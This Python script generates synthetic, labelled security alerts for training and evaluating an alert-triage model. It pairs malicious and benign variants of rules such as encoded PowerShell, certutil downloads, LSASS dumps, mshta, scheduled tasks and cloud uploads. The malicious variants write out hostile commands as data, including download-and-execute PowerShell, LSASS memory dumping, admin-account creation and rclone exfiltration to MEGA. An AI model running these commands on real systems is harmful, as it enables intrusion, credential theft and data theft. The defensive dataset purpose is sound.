"""Synthetic, labelled security alert generator.

Each scenario produces alerts from the SAME detection rule in two flavours:
a malicious (true positive) variant and a benign look-alike (false positive).
The model therefore has to read the evidence (parent process, signer, path,
destination, volume, timing) rather than the rule name.

Scenarios are split into two groups:
  * IN_DIST  - used for training and for the in-distribution eval set
  * HELD_OUT - never seen in training; used for the out-of-distribution eval set,
               to measure whether the model generalises to unseen attack types.

Everything is seeded, so the dataset is fully reproducible.
"""
from __future__ import annotations

import argparse
import base64
import json
import random
import string
from pathlib import Path
from typing import Callable

from .prompts import prompt_messages, target_json

# --------------------------------------------------------------------------- entities

FIRST = ["alice", "ben", "chen", "divya", "ethan", "farah", "gopal", "hui", "ivan", "jia",
         "kumar", "lina", "marcus", "nur", "omar", "priya", "qing", "raj", "siti", "tom",
         "umar", "vivian", "wei", "xin", "yusuf", "zara"]
LAST = ["tan", "lim", "ng", "wong", "lee", "goh", "ong", "teo", "koh", "chua", "singh",
        "rahman", "kumar", "smith", "garcia", "nguyen", "ali", "chan", "ho", "yeo"]
DEPTS = ["fin", "hr", "ops", "eng", "sales", "legal", "mkt", "it", "trd", "risk"]
TLDS_BAD = ["top", "xyz", "shop", "click", "icu", "live", "cfd", "sbs", "online", "site"]
WORDS = ["cloud", "secure", "update", "verify", "cdn", "portal", "auth", "sync", "data",
         "login", "check", "docs", "share", "mail", "office", "files", "app", "api"]
COUNTRIES_BAD = ["RU", "KP", "IR", "NG", "BR", "VN", "RO", "UA", "CN", "NL"]


def user(rng: random.Random) -> str:
    return f"{rng.choice(FIRST)}.{rng.choice(LAST)}"


def host(rng: random.Random, kind: str = "wks") -> str:
    prefix = {"wks": "WKS", "srv": "SRV", "web": "WEB", "dc": "DC", "jmp": "JMP"}[kind]
    return f"{prefix}-{rng.choice(DEPTS).upper()}-{rng.randint(1, 999):03d}"


def internal_ip(rng: random.Random) -> str:
    return f"10.{rng.randint(0, 40)}.{rng.randint(0, 255)}.{rng.randint(2, 254)}"


def external_ip(rng: random.Random) -> str:
    first = rng.choice([5, 31, 45, 62, 77, 85, 91, 103, 141, 176, 185, 193, 194, 212])
    return f"{first}.{rng.randint(0, 255)}.{rng.randint(0, 255)}.{rng.randint(2, 254)}"


def bad_domain(rng: random.Random) -> str:
    style = rng.random()
    if style < 0.4:
        name = "".join(rng.choices(string.ascii_lowercase, k=rng.randint(7, 12)))
    elif style < 0.8:
        name = f"{rng.choice(WORDS)}-{rng.choice(WORDS)}{rng.randint(1, 99)}"
    else:
        name = f"{rng.choice(WORDS)}{rng.choice(WORDS)}"
    return f"{name}.{rng.choice(TLDS_BAD)}"


def rand_name(rng: random.Random, k: int = 6) -> str:
    return "".join(rng.choices(string.ascii_lowercase + string.digits, k=k))


def ts(rng: random.Random, business_hours: bool | None = None) -> str:
    if business_hours is None:
        hour = rng.randint(0, 23)
    elif business_hours:
        hour = rng.randint(9, 18)
    else:
        hour = rng.choice([0, 1, 2, 3, 4, 5, 22, 23])
    return f"2026-{rng.randint(1, 11):02d}-{rng.randint(1, 28):02d}T{hour:02d}:{rng.randint(0, 59):02d}:{rng.randint(0, 59):02d}Z"


def b64_ps(cmd: str) -> str:
    return base64.b64encode(cmd.encode("utf-16-le")).decode()


def edr(rule, severity, hostname, username, image, cmd, parent, signer, rng, extra=None, business=None):
    alert = {
        "source": "EDR",
        "rule": rule,
        "severity": severity,
        "timestamp": ts(rng, business),
        "host": hostname,
        "user": username,
        "process": {"image": image, "command_line": cmd, "parent_image": parent, "signer": signer},
    }
    if extra:
        alert.update(extra)
    return alert


def lab(tp: bool, technique: str | None, confidence: str, reason: str) -> dict:
    return {
        "verdict": "true_positive" if tp else "false_positive",
        "technique": technique if tp else None,
        "confidence": confidence,
        "reason": reason,
    }


# --------------------------------------------------------------------------- scenarios
# Each scenario: f(rng, malicious: bool) -> (alert, label)

def encoded_powershell(rng, mal):
    u, h = user(rng), host(rng)
    rule = "Encoded PowerShell command line"
    if mal:
        parent = rng.choice([r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
                             r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE",
                             r"C:\Windows\System32\wscript.exe", r"C:\Windows\System32\mshta.exe"])
        payload = (f"IEX (New-Object Net.WebClient).DownloadString('http://{bad_domain(rng)}/"
                   f"{rand_name(rng)}.ps1')")
        cmd = f"powershell.exe -nop -w hidden -enc {b64_ps(payload)}"
        pname = parent.split("\\")[-1]
        return (edr(rule, "high", h, u, r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", cmd,
                    parent, "Microsoft Windows", rng),
                lab(True, "T1059.001", "high",
                    f"Hidden encoded PowerShell spawned by {pname} downloads and executes a remote script."))
    parent = rng.choice([r"C:\Windows\CCM\CcmExec.exe",
                         r"C:\Program Files\Microsoft Intune Management Extension\AgentExecutor.exe"])
    payload = rng.choice(["Get-WmiObject Win32_Product | Select Name,Version",
                          "Get-ItemProperty HKLM:\\Software\\Policies\\Corp\\Baseline",
                          "Get-BitLockerVolume | Select MountPoint,ProtectionStatus"])
    cmd = f"powershell.exe -NoProfile -ExecutionPolicy Bypass -enc {b64_ps(payload)}"
    pname = parent.split("\\")[-1]
    return (edr(rule, "medium", h, "NT AUTHORITY\\SYSTEM", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                cmd, parent, "Microsoft Windows", rng),
            lab(False, None, "high",
                f"Encoded inventory script run as SYSTEM by the endpoint management agent {pname}, with no network download."))


def certutil_download(rng, mal):
    u, h = user(rng), host(rng)
    rule = "Certutil used with URL"
    if mal:
        dst = bad_domain(rng)
        fname = rand_name(rng) + rng.choice([".exe", ".dll", ".txt"])
        cmd = f"certutil.exe -urlcache -split -f http://{dst}/{fname} C:\\Users\\Public\\{fname}"
        return (edr(rule, "high", h, u, r"C:\Windows\System32\certutil.exe", cmd, r"C:\Windows\System32\cmd.exe",
                    "Microsoft Windows", rng, {"network": {"dst_domain": dst, "dst_port": 80}}),
                lab(True, "T1105", "high",
                    f"Certutil downloads {fname} from untrusted domain {dst} into C:\\Users\\Public, a common LOLBin ingress pattern."))
    dst = rng.choice(["pki.corp.internal", "crl.corp.internal", "ocsp.corp.internal"])
    cmd = f"certutil.exe -urlcache -f http://{dst}/CorpIssuingCA.crl"
    return (edr(rule, "medium", h, "NT AUTHORITY\\SYSTEM", r"C:\Windows\System32\certutil.exe", cmd,
                r"C:\Windows\System32\svchost.exe", "Microsoft Windows", rng,
                {"network": {"dst_domain": dst, "dst_port": 80}}),
            lab(False, None, "high", f"Certutil refreshes a certificate revocation list from internal PKI host {dst}."))


def lsass_access(rng, mal):
    u, h = user(rng), host(rng)
    rule = "Process accessed LSASS memory"
    if mal:
        variant = rng.random()
        if variant < 0.5:
            cmd = f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {rng.randint(500, 1200)} C:\\Windows\\Temp\\{rand_name(rng)}.dmp full"
            image, signer = r"C:\Windows\System32\rundll32.exe", "Microsoft Windows"
        else:
            cmd = f"{rand_name(rng)}.exe -accepteula -ma lsass.exe C:\\ProgramData\\{rand_name(rng)}.dmp"
            image, signer = f"C:\\ProgramData\\{rand_name(rng)}.exe", "Unsigned"
        return (edr(rule, "critical", h, u, image, cmd, r"C:\Windows\System32\cmd.exe", signer, rng,
                    {"target_process": "lsass.exe", "granted_access": "0x1fffff"}),
                lab(True, "T1003.001", "high", "LSASS memory is dumped to a file, which indicates credential theft."))
    image, signer = rng.choice([
        (r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.24090.11-0\MsMpEng.exe", "Microsoft Corporation"),
        (r"C:\Program Files\CrowdStrike\CSFalconService.exe", "CrowdStrike, Inc."),
        (r"C:\Windows\System32\svchost.exe", "Microsoft Windows"),
    ])
    pname = image.split("\\")[-1]
    return (edr(rule, "medium", h, "NT AUTHORITY\\SYSTEM", image, pname, r"C:\Windows\System32\services.exe", signer, rng,
                {"target_process": "lsass.exe", "granted_access": "0x1010"}),
            lab(False, None, "high",
                f"Signed system or security product {pname} reads LSASS with limited query access and writes no dump file."))


def clickfix_mshta(rng, mal):
    u, h = user(rng), host(rng)
    rule = "MSHTA executed remote or HTA content"
    if mal:
        dst = bad_domain(rng)
        cmd = rng.choice([
            f'mshta.exe https://{dst}/{rand_name(rng)} # I am not a robot - reCAPTCHA Verification ID: {rng.randint(1000, 9999)}',
            f'mshta.exe "https://{dst}/verify.hta"',
        ])
        return (edr(rule, "high", h, u, r"C:\Windows\System32\mshta.exe", cmd, r"C:\Windows\explorer.exe",
                    "Microsoft Windows", rng, {"network": {"dst_domain": dst, "dst_port": 443}}),
                lab(True, "T1218.005", "high",
                    f"User pasted a command into the Run dialog that makes mshta fetch content from {dst}, a ClickFix-style lure."))
    path = rng.choice([r"\\fileserver.corp.internal\apps\TimesheetLauncher.hta",
                       r"C:\Program Files (x86)\LegacyHR\hrportal.hta"])
    return (edr(rule, "low", h, u, r"C:\Windows\SysWOW64\mshta.exe", f'mshta.exe "{path}"',
                r"C:\Windows\explorer.exe", "Microsoft Windows", rng, business=True),
            lab(False, None, "medium", "mshta opens a known internal legacy HTA application from a corporate path, with no internet destination."))


def schtask_persistence(rng, mal):
    u, h = user(rng), host(rng)
    rule = "Scheduled task created"
    if mal:
        name = rng.choice(["OneDriveUpdater", "ChromeUpdateTask", "SystemHealth", "WinSvcCheck"]) + str(rng.randint(1, 99))
        path = f"C:\\Users\\{u}\\AppData\\Roaming\\{rand_name(rng)}\\{rand_name(rng)}.exe"
        cmd = f'schtasks.exe /create /tn "{name}" /tr "{path}" /sc minute /mo {rng.choice([5, 10, 15])} /f'
        return (edr(rule, "high", h, u, r"C:\Windows\System32\schtasks.exe", cmd,
                    rng.choice([r"C:\Windows\System32\cmd.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"]),
                    "Microsoft Windows", rng),
                lab(True, "T1053.005", "high",
                    f"Task '{name}' imitates an updater but runs an unsigned binary from the user's AppData every few minutes."))
    vendor = rng.choice([
        ("GoogleUpdateTaskMachineUA", r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe", "Google LLC"),
        ("Adobe Acrobat Update Task", r"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\AdobeARM.exe", "Adobe Inc."),
        ("MicrosoftEdgeUpdateTaskMachineCore", r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe", "Microsoft Corporation"),
    ])
    cmd = f'schtasks.exe /create /tn "{vendor[0]}" /tr "{vendor[1]}" /sc daily /f'
    return (edr(rule, "low", h, "NT AUTHORITY\\SYSTEM", r"C:\Windows\System32\schtasks.exe", cmd, vendor[1],
                vendor[2], rng),
            lab(False, None, "high", f"Signed {vendor[2]} installer registers its standard daily update task from Program Files."))


def local_account(rng, mal):
    rule = "Local account added to Administrators"
    acct = rng.choice(["support$", "helpdesk", "svc_backup2", "admin1", "sqlsvc"])
    if mal:
        h = host(rng, "web")
        cmd = f"cmd.exe /c net user {acct} {rand_name(rng, 10)} /add && net localgroup administrators {acct} /add"
        return (edr(rule, "critical", h, "IIS APPPOOL\\DefaultAppPool", r"C:\Windows\System32\cmd.exe", cmd,
                    r"C:\Windows\System32\inetsrv\w3wp.exe", "Microsoft Windows", rng, business=False),
                lab(True, "T1136.001", "high",
                    f"IIS worker process w3wp.exe creates admin account {acct}, which indicates a web shell on the server."))
    h = host(rng, "srv")
    cmd = f"net localgroup administrators CORP\\{user(rng)}-adm /add"
    return (edr(rule, "medium", h, "CORP\\svc_provision", r"C:\Windows\System32\net.exe", cmd,
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "Microsoft Windows", rng,
                {"change_ticket": f"CHG{rng.randint(100000, 999999)}", "source_host": host(rng, "jmp")}, business=True),
            lab(False, None, "medium",
                "Provisioning service account adds a domain admin account from a jump host under an approved change ticket."))


def brute_force(rng, mal):
    rule = "Multiple failed logons followed by success"
    u = user(rng)
    if mal:
        ip, cc = external_ip(rng), rng.choice(COUNTRIES_BAD)
        alert = {"source": "SIEM", "rule": rule, "severity": "high", "timestamp": ts(rng, False),
                 "user": u, "target": rng.choice(["vpn.corp.example", "owa.corp.example", "citrix.corp.example"]),
                 "src_ip": ip, "src_country": cc, "failed_count": rng.randint(150, 2000),
                 "distinct_usernames_tried": rng.randint(20, 400), "success_after_failures": True,
                 "mfa": rng.choice(["not_enforced", "approved_after_push_spam"])}
        return alert, lab(True, "T1110", "high",
                          f"{alert['failed_count']} failures across many usernames from foreign IP {ip} ({cc}) then a successful login.")
    alert = {"source": "SIEM", "rule": rule, "severity": "medium", "timestamp": ts(rng, True),
             "user": u, "target": "login.corp.example", "src_ip": internal_ip(rng), "src_country": "SG",
             "failed_count": rng.randint(5, 15), "distinct_usernames_tried": 1, "success_after_failures": True,
             "mfa": "passed", "note": "password changed 2 hours earlier"}
    return alert, lab(False, None, "medium",
                      "A few failures for one user from an internal IP right after a password change, then MFA passed.")


def c2_beacon(rng, mal):
    rule = "Periodic outbound connections (beaconing)"
    h = host(rng)
    if mal:
        dst = bad_domain(rng)
        alert = {"source": "SIEM", "rule": rule, "severity": "high", "timestamp": ts(rng), "host": h,
                 "process": f"C:\\Users\\Public\\{rand_name(rng)}.exe", "dst_domain": dst, "dst_ip": external_ip(rng),
                 "dst_port": rng.choice([443, 8443, 80]), "interval_seconds": rng.choice([30, 60, 120, 300]),
                 "jitter_pct": rng.randint(0, 15), "connections_24h": rng.randint(300, 2800),
                 "domain_age_days": rng.randint(1, 20)}
        return alert, lab(True, "T1071.001", "high",
                          f"Unsigned binary in C:\\Users\\Public beacons at a fixed interval to {dst}, registered {alert['domain_age_days']} days ago.")
    dst, proc = rng.choice([
        ("settings-win.data.microsoft.com", r"C:\Windows\System32\svchost.exe"),
        ("update.googleapis.com", r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
        ("officecdn.microsoft.com", r"C:\Program Files\Common Files\microsoft shared\ClickToRun\OfficeClickToRun.exe"),
    ])
    alert = {"source": "SIEM", "rule": rule, "severity": "low", "timestamp": ts(rng), "host": h,
             "process": proc, "dst_domain": dst, "dst_ip": external_ip(rng), "dst_port": 443,
             "interval_seconds": rng.choice([300, 900, 3600]), "jitter_pct": rng.randint(5, 30),
             "connections_24h": rng.randint(20, 300), "domain_age_days": rng.randint(4000, 9000)}
    return alert, lab(False, None, "high", f"Signed software polls its long-established vendor update service {dst}.")


# --- held-out scenarios (never in training data) -------------------------------

def webshell_child(rng, mal):
    rule = "Web server process spawned a shell"
    h = host(rng, "web")
    if mal:
        cmd = rng.choice(["cmd.exe /c whoami && ipconfig /all", "cmd.exe /c net group \"domain admins\" /domain",
                          "cmd.exe /c powershell -c Get-Process"])
        return (edr(rule, "critical", h, "IIS APPPOOL\\DefaultAppPool", r"C:\Windows\System32\cmd.exe", cmd,
                    r"C:\Windows\System32\inetsrv\w3wp.exe", "Microsoft Windows", rng),
                lab(True, "T1505.003", "high", "IIS worker process spawns cmd.exe running discovery commands, which indicates a web shell."))
    cmd = (r'"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /noconfig /fullpaths '
           rf'@"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\{rand_name(rng, 8)}\{rand_name(rng, 8)}.cmdline"')
    return (edr(rule, "medium", h, "IIS APPPOOL\\DefaultAppPool",
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe", cmd,
                r"C:\Windows\System32\inetsrv\w3wp.exe", "Microsoft Corporation", rng),
            lab(False, None, "high", "w3wp.exe runs the signed C# compiler on ASP.NET temporary files, which is normal dynamic page compilation."))


def cloud_exfil(rng, mal):
    rule = "Large upload to cloud storage"
    u, h = user(rng), host(rng)
    if mal:
        tool = rng.choice([(r"C:\ProgramData\rc\rclone.exe", "rclone.exe copy D:\\Finance mega:backup --transfers 16", "Unsigned"),
                           (r"C:\Users\Public\r.exe", "r.exe copy \\\\fs01\\share mega:x -q", "Unsigned")])
        alert = edr(rule, "high", h, u, tool[0], tool[1], r"C:\Windows\System32\cmd.exe", tool[2], rng,
                    {"network": {"dst_domain": rng.choice(["g.api.mega.co.nz", "bfs.mega.co.nz"]), "bytes_out_gb": rng.randint(8, 120)}},
                    business=False)
        return alert, lab(True, "T1567.002", "high", "Unsigned rclone copies a large volume of file share data to MEGA outside business hours.")
    alert = edr(rule, "low", h, u, r"C:\Program Files\Microsoft OneDrive\OneDrive.exe", "OneDrive.exe /background",
                r"C:\Windows\explorer.exe", "Microsoft Corporation", rng,
                {"network": {"dst_domain": "corp-my.sharepoint.com", "bytes_out_gb": rng.randint(1, 6)}}, business=True)
    return alert, lab(False, None, "high", "Signed OneDrive client syncs files to the company's own SharePoint tenant during work hours.")


def aws_recon(rng, mal):
    rule = "AWS IAM enumeration burst"
    if mal:
        alert = {"source": "CloudTrail", "rule": rule, "severity": "high", "timestamp": ts(rng),
                 "principal": f"arn:aws:iam::4{rng.randint(10**10, 10**11 - 1)}:user/{user(rng)}",
                 "src_ip_first_seen_for_principal": True, "src_ip": external_ip(rng), "src_country": rng.choice(COUNTRIES_BAD),
                 "user_agent": rng.choice(["Boto3/1.34 Python/3.11", "aws-cli/2.15 Linux"]),
                 "api_calls": ["GetCallerIdentity", "ListUsers", "ListRoles", "GetAccountAuthorizationDetails", "ListBuckets"],
                 "call_count_10m": rng.randint(80, 600)}
        return alert, lab(True, "T1087.004", "high",
                          "An IAM user key used for the first time from a foreign IP immediately enumerates IAM, which suggests leaked credentials.")
    alert = {"source": "CloudTrail", "rule": rule, "severity": "low", "timestamp": ts(rng),
             "principal": f"arn:aws:sts::4{rng.randint(10**10, 10**11 - 1)}:assumed-role/SecurityAudit-CSPM/scanner",
             "src_ip_first_seen_for_principal": False, "src_ip": external_ip(rng), "src_country": "SG",
             "user_agent": "cspm-scanner/3.2", "api_calls": ["ListUsers", "ListRoles", "GetAccountAuthorizationDetails"],
             "call_count_10m": rng.randint(50, 400), "schedule": "daily 02:00 UTC"}
    return alert, lab(False, None, "high", "The scheduled security audit role runs its daily IAM inventory scan.")


RULE_SEVERITY = {
    "encoded_powershell": "medium", "certutil_download": "medium", "lsass_access": "high",
    "clickfix_mshta": "medium", "schtask_persistence": "low", "local_account": "high",
    "brute_force": "medium", "c2_beacon": "medium", "webshell_child": "high",
    "cloud_exfil": "medium", "aws_recon": "medium",
}

IN_DIST: dict[str, Callable] = {
    "encoded_powershell": encoded_powershell,
    "certutil_download": certutil_download,
    "lsass_access": lsass_access,
    "clickfix_mshta": clickfix_mshta,
    "schtask_persistence": schtask_persistence,
    "local_account": local_account,
    "brute_force": brute_force,
    "c2_beacon": c2_beacon,
}
HELD_OUT: dict[str, Callable] = {
    "webshell_child": webshell_child,
    "cloud_exfil": cloud_exfil,
    "aws_recon": aws_recon,
}


def make_examples(scenarios: dict[str, Callable], n: int, seed: int, tp_ratio: float = 0.4) -> list[dict]:
    rng = random.Random(seed)
    names = sorted(scenarios)
    out = []
    for i in range(n):
        name = names[i % len(names)]
        mal = rng.random() < tp_ratio
        alert, label = scenarios[name](rng, mal)
        # Severity comes from the rule, not the outcome, so it cannot leak the label.
        alert["severity"] = RULE_SEVERITY[name]
        out.append({"id": f"{name}-{seed}-{i}", "scenario": name, "alert": alert, "label": label})
    return out


def dedupe_against(examples: list[dict], seen: set[str]) -> list[dict]:
    """Drop examples whose alert text already appears in another split (prevents leakage)."""
    kept = []
    for ex in examples:
        key = json.dumps(ex["alert"], sort_keys=True)
        if key not in seen:
            seen.add(key)
            kept.append(ex)
    return kept


def build_splits(seed: int = 7, n_sft: int = 1200, n_rl: int = 400, n_eval: int = 240, n_ood: int = 120) -> dict[str, list[dict]]:
    seen: set[str] = set()
    eval_iid = dedupe_against(make_examples(IN_DIST, n_eval, seed + 1), seen)
    eval_ood = dedupe_against(make_examples(HELD_OUT, n_ood, seed + 2), seen)
    sft = dedupe_against(make_examples(IN_DIST, n_sft, seed + 3), seen)
    rl = dedupe_against(make_examples(IN_DIST, n_rl, seed + 4), seen)
    return {"sft_train": sft, "rl_train": rl, "eval_iid": eval_iid, "eval_ood": eval_ood}


def to_sft_record(ex: dict) -> dict:
    # Prompt/completion format: TRL then computes the loss on the answer only, not on the alert text.
    return {"prompt": prompt_messages(ex["alert"]),
            "completion": [{"role": "assistant", "content": target_json(ex["label"])}]}


def to_rl_record(ex: dict) -> dict:
    return {"prompt": prompt_messages(ex["alert"]), "gold_verdict": ex["label"]["verdict"],
            "gold_technique": ex["label"]["technique"] or ""}


def write_jsonl(path: Path, rows: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", encoding="utf-8") as f:
        for r in rows:
            f.write(json.dumps(r) + "\n")


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--out", default="data")
    ap.add_argument("--seed", type=int, default=7)
    args = ap.parse_args()
    out = Path(args.out)
    splits = build_splits(args.seed)
    write_jsonl(out / "sft_train.jsonl", [to_sft_record(e) for e in splits["sft_train"]])
    write_jsonl(out / "rl_train.jsonl", [to_rl_record(e) for e in splits["rl_train"]])
    write_jsonl(out / "eval_iid.jsonl", splits["eval_iid"])
    write_jsonl(out / "eval_ood.jsonl", splits["eval_ood"])
    for k, v in splits.items():
        tp = sum(e["label"]["verdict"] == "true_positive" for e in v)
        print(f"{k:10s} {len(v):5d} examples  ({tp} true positives)")


if __name__ == "__main__":
    main()
